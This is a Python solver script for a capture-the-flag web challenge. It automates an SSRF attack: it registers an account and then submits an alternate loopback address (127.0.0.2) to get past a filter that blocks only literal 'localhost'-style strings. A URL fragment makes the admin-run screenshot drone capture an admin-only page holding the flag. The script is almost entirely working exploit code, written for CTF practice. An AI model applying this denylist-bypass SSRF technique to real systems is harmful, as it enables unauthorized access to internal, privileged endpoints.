#!/usr/bin/env python3
"""
Autosolver for SiteCheck (SunshineCTF 2026).

Chain:
  1. Register / log in as an ordinary inspector.
  2. SSRF: the URL filter only denies the literal strings 'localhost',
     '127.0.0.1' and '0.0.0.0'. Point the drone at an alternate loopback
     address (127.0.0.2) which the filter misses but which still reaches the
     app. The drone runs as 'admin', so it renders admin-only pages.
  3. The flag lives on the admin personnel file, below the screenshot fold.
     Use a URL fragment (#clearance) so the browser scrolls it into the
     viewport before the snapshot is taken.

The flag is only visible in the returned PNG. Run with an OCR tool installed,
or just open solve_flag.png and read it.

Usage: python3 solve.py http://CHALLENGE_HOST:3000
"""
import sys
import re
import time
import requests

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:3000").rstrip("/")
# Internal port the app listens on inside the container (loopback target).
INTERNAL = "http://127.0.0.2:3000"
PAYLOAD = f"{INTERNAL}/profile#clearance"


def main():
    s = requests.Session()
    user = f"solver_{int(time.time())}"

    # 1. Enlist.
    s.post(f"{BASE}/register", data={"username": user, "password": "solve-pass-123"},
           allow_redirects=True)

    # 2 + 3. SSRF to the admin profile with a fragment that reveals the flag.
    r = s.post(f"{BASE}/scan", data={"url": PAYLOAD}, allow_redirects=True)
    if "will not inspect" in r.text:
        print("[!] Payload was blocked by the filter:", PAYLOAD)
        sys.exit(1)

    m = re.search(r"/screenshots/[0-9a-f-]+\.png", r.text)
    if not m:
        print("[!] No screenshot in the result page. Response snippet:")
        print(r.text[:500])
        sys.exit(1)

    shot_url = BASE + m.group(0)
    img = s.get(shot_url)
    out = "solve_flag.png"
    with open(out, "wb") as f:
        f.write(img.content)
    print(f"[+] SSRF + fragment succeeded.")
    print(f"[+] Flag snapshot saved to {out} ({len(img.content)} bytes).")

    # Best-effort OCR if pytesseract is available.
    try:
        import pytesseract
        from PIL import Image
        text = pytesseract.image_to_string(Image.open(out))
        flag = re.search(r"sun\{[^}]+\}", text)
        if flag:
            print("[+] FLAG:", flag.group(0))
        else:
            print("[i] OCR ran but found no flag pattern; open", out, "to read it.")
    except Exception:
        print("[i] Install pytesseract+tesseract for auto-OCR, or open", out, "to read the flag.")


if __name__ == "__main__":
    main()
